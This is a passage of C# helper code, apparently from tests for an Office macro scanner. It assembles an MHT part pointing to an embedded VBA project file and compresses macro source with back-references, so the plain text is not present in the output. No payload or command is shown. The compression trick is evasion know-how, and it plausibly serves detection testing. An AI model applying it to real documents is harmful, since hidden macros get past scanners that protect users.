        $"--b\r\nContent-Location: file:///C:/files/oledata.mso\r\nContent-Transfer-Encoding: base64\r\n\r\n{project}\r\n--b--";

    private static byte[] Sample(string name) => File.ReadAllBytes(Path.Combine(AppContext.BaseDirectory, "Samples", name));

    private static byte[] Record(ushort type, byte[] data)
    {
        var record = new byte[data.Length + 4];
        BinaryPrimitives.WriteUInt16LittleEndian(record, type);
        BinaryPrimitives.WriteUInt16LittleEndian(record.AsSpan(2), (ushort)data.Length);
        data.CopyTo(record, 4);
        return record;
    }

    /// <summary>Uses a reference for each repeated "e " and "t ", so that the text is not there as it is.</summary>
    private static byte[] Compress(string code)
    {
        var output = new List<byte> { 1, 0, 0 };
        var bytes = Encoding.Latin1.GetBytes(code);
        for (var at = 0; at < bytes.Length;)
        {
            var flags = output.Count;
            output.Add(0);
            for (var bit = 0; bit < 8 && at < bytes.Length; bit++)
            {
                var source = at < 20 ? -1 : bytes.AsSpan(0, at).LastIndexOf(bytes.AsSpan(at, Math.Min(3, bytes.Length - at)));
                if (source < 0 || at + 3 > bytes.Length)
                {
                    output.Add(bytes[at++]);
                    continue;
                }

                var distanceBits = Math.Max(4, (int)Math.Ceiling(Math.Log2(at)));
                output[flags] |= (byte)(1 << bit);
                output.AddRange(BitConverter.GetBytes((ushort)((at - source - 1) << (16 - distanceBits))));
                at += 3;
            }
        }

        BinaryPrimitives.WriteUInt16LittleEndian(System.Runtime.InteropServices.CollectionsMarshal.AsSpan(output)[1..], (ushort)(0xB000 | (output.Count - 1 - 3)));
        return [.. output];
    }
}
